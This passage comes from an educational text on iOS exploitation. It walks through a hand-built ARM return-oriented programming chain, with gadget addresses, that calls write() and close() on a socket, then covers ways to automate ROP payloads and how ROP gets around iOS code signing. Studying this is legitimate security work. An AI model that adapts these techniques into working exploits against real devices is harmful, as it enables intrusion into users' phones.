
blx will jump to 0x2fe0ccc1.

```
2fe00c30              4680          mov     r8, r0
2fe00c32              4630          mov     r0, r6
2fe00c34              f8d20c00      ldr.w   r2, [r2, #192]
2fe00c38              4790          blx     r2
```

```
*/
i++;
i++;
payload[i] = (4 + 192)/4 = 0x2fe0bc9;
/* this is used by the previous gadget to obtain a valid address for r2 to
jump to:
2fe05bc8          bdea  pop {r1, r3, r5, r6, r7, pc}
*/
```

The final step is to set R2 to 4, which is the size of the string you want to write. Point R1 to the stack location containing the string "TEST" and call write():

```
i++;
payload[i] = 0x00; //r1
i++;
payload[i] = 0x2fe0b7d5; //r3 bdf0 pop {r4, r5, r6, r7, pc}
i++;
payload[i] = 0x00; //r5
i++;
payload[i] = 0x00; //r6
i++;
payload[i] = 0x2fe00040; //the value pointed by this + 12 is a 4,
the size of the string we want to write
i++;
payload[i] = 0x2fe0f4c5; //pc
/*
2fe0f4c4              a903          add     r1, sp, #12
2fe0f4c6              4640          mov     r0, r8
2fe0f4c8              6c8a          ldr     r2, [r7, #12]
2fe0f4ca              4798          blx     r3
r1 will point to the string, r0 to the sock variable and r2 to 4
*/
i++;
payload[i] = 0x2fe1d730; //r4, address of _write()
i++;
payload[i] = 0x00; //r5
i++;
payload[i] = 0x00; //r6
i++;
payload[i] = 0x54534554; //r7 points to "TEST" but for no good reasons.
Only r1 needs to point here. This is just a side effect.
i++;
payload[i] = 0x2fe076d3; //pc
/*
2fe076d2              47a0          blx     r4
2fe076d4 b003 add sp, #12
2fe076d6 bd90 pop {r4, r7, pc}
*/
```

The procedure for calling close() is pretty much identical, except that only R0 needs to be set to the sock descriptor (still stored in R8):

```
payload[i] = 0x0; //unused
i++;
payload[i] = 0x0; //unused
i++;
payload[i] = 0x0; //unused
i++;
payload[i] = 0x0; //r4
i++;
payload[i] = 0x0; //r7
i++;
payload[i] = 0x2fe05bc9; //pc bdea pop {r1, r3, r5, r6, r7, pc}
i++;
payload[i] = 0x0; //r1
i++;
payload[i] = 0x2fe1cfc8d; //r3, bdb0 pop {r4, r5, r7, pc}
i++;
payload[i] = 0x0; //r5
i++;
payload[i] = 0x0; //r7
i++;
payload[i] = 0x2fe076d6;
```

```
//arbitrary valid address to not crash when r2 is
read from r7 + #12
i++;
payload[i] = 0x2fe0f4c5; //pc
*/
```

```
/*
2fe0f4c4 a903 add r1, sp, #12
2fe0f4c6 4640 mov r0, r8
2fe0f4c8 68fa ldr r2, [r7, #12]
2fe0f4ca 4798 blx r3
*/
```

```
i++;
payload[i] = 0x2fe1d55c; //r4, address of close()
i++;
payload[i] = 0x0; //r5
i++;
payload[i] = 0x0; //r7
i++;
payload[i] = 0x2fe076d3; //pc
/*
2fe076d2 47a0 blx r4
2fe076d4 b003 add sp, #12
2fe076d6 bd90 pop {r4, r7, pc}
```

```
/*
i++;
payload[i] = 0x0; //unused
i++;
payload[i] = 0x0; //unused
i++;
payload[i] = 0x0; //unused
i++;
payload[i] = 0xcccccccc; //end of payload
i++;
payload[i] = 0xcccccccc; //end of payload
i++;
payload[i] = 0xcccccccc; //end of payload pc crashes here
```

In this example, you may have noticed that even a really simple set of operations, such as writing to a remote server and closing the connection to it, can be quite lengthy when ported to ROP. This is especially true when the number of usable instructions at the attacker's disposal is limited.

The next section discusses a number of strategies to automate the process of finding and chaining instruction sequences.

## Automating ROP Payload Construction

It should be fairly clear by now that the process of finding suitable instructions by hand is cumbersome and could be time-consuming. During the past couple of years there have been many different proposed approaches to automating the process.

Kornau showed one of the most complete, albeit resource-intense, methodologies: http://static.googleusercontent.com/external_content/untrusted_dlcp/www.synack.com/en/downloads/kornau-tim--diplomarbeit--rop.pdf.

The idea behind this approach follows a number of steps. First, because any assembly instruction set tends to be really rich in terms of instructions, and each instruction can perform multiple operations at once, it is handy to have a way to reduce the number of instructions under consideration.

To this end, each binary is first translated into an intermediate language that has fewer instructions, where each one of these new instructions performs one and only one operation.

Once a binary is translated into this intermediate language, through some algorithms that are outside the scope of this chapter, it is possible to have a set of instructions chained together. Those instruction sequences are commonly referred to as gadgets. Each gadget has a specific use case; for instance, you could have the gadget move a register into another register or perform a syscall. Of course, the attacker cannot expect to find exactly what he needs in a binary. Therefore, a gadget might be carrying other operations besides the ones needed to achieve a specific task. These additional operations are called side effects.

At this stage, the attacker has all the gadgets he could possibly find in a given binary. This is not enough, though, because another time-consuming phase is joining together gadgets to create a meaningful payload.

As explained before, each gadget has side effects, and when writing a payload you have to take these side effects into account. For instance, a gadget that performs a syscall might also, as a side effect, clobber the contents of a register. If you needed that register content intact, you would have to find a different gadget that is semantically equivalent but with different side effects, or take the clobbering into account and use a gadget before the “perform syscall” gadget to save the contents of the register and restore it after the system call.

To streamline this process, you can use a compiler. A ROP compiler is a piece of software that automatically chains gadgets together, taking into account side effects for each gadget that is used. One of the most common techniques to implement such a compiler is to use a Satisfiability Modulo Theory (SMT) solver that will go through each available gadget for an operation and verify whether the conditions on the previous chain of gadgets are verified by that one.

Although this process of finding all the gadgets, annotating them with side effects, and using a compiler to create payloads, is the formally correct way of solving the payload creation problem, it can be time-consuming and not worth it depending on the attacker’s needs. For these reasons, a simpler approach was proposed.

If the binary is large enough to include multiple gadgets for a given operation, you can handpick the ones that are mostly side-effect free, so that you don’t need to worry about possible problems when chaining them together. Once you have done so, you can write a simple wrapper around those gadgets in your favorite programming language and use it to construct the payload.

Two great examples of this approach are comex’s Saffron ROP payload for ARM and Dino Dai Zovi’s BISC for x86. To give you a sense of how this idea works in practice, you can examine one of the Python functions found in Saffron to load r0 from an address:

```
def load_r0_from(address):
    gadget([R4, address, PC='(+ 20 68 90 bd', '- 00 00 94 e5 90 80 bd e8'), a='r4, R7, PC')
```

What this function does is to search the available gadget sources for one of the two-byte sequences. The first one, in Thumb mode, 20 68 90 db, corresponds to the following instructions:

- 6820 ldr r0, [r4, #0]
- bd90 pop {r4, r7, pc}

The second one in ARM mode corresponds to:

- e5940000 ldr r0, [r4]
- e8bd8090 ldmia sp!, {r4, r7, pc}

This approach obviously has some drawbacks. In fact, it is in general possible to perform the same operations with a huge number of different instruction sequences. Therefore, if you forgot a valid binary pattern you might wrongly assume that a given operation is not possible given the gadgets available.

On the other hand, writing such a tool is much faster than the approach using an SMT solver, and in the cases where a huge library or set of libraries is available, it is pretty much all an attacker needs. In the iOS case, if you are able to leak the address of one of the libraries in the dyld_shared_cache, you have at your disposal the entire cache, which is roughly 200 MB in size and contains virtually all the gadgets you might need.

## What Can You Do with ROP on iOS?

iOS employs code signing for all the applications present on the device. Code signing can be seen as an enhanced version of DEP-like countermeasures. In fact, on most iOSs even when the protection is enabled, it is possible in one way or another to allocate memory pages that are writable, readable, and executable. This results in a defeat of the countermeasure, and for that reason, most of the ROP shellcodes are very simple snippets that aim at disabling the non-executable protection and then pivot to a standard shellcode.

Unfortunately, this is not possible on iOS because no known ways of disabling code signing from userland exist. The attacker is therefore left with three options. The first one is to write the entire payload using ROP. Later in this chapter you see a real-life example of such a payload.

The second one is to use ROP to chain together two different exploits, a remote one and a local one for the kernel. By doing this the attacker can bypass the userland code signing and execute a normal payload in either kernel space or userland. A famous example of such a combination is shown at the end of the chapter.

Finally, if the exploit targets a recent version of MobileSafari, a ROP payload can write a standard payload to the memory pages reserved for JIT code. In fact, to speed up the browser performances most JavaScript engines employ Just-in-time compilation that requires pages to be readable, writable, and executable (see Chapter 4 for more information on this topic for iOS).

## Testing ROP Payloads

It is clear by now that the process of writing and testing a ROP payload can be quite long and cumbersome. The problem is augmented by the fact that applications cannot be debugged on a factory (non-jailbroken) device. This means that the only way for an attacker to test with an exploit (for example, one
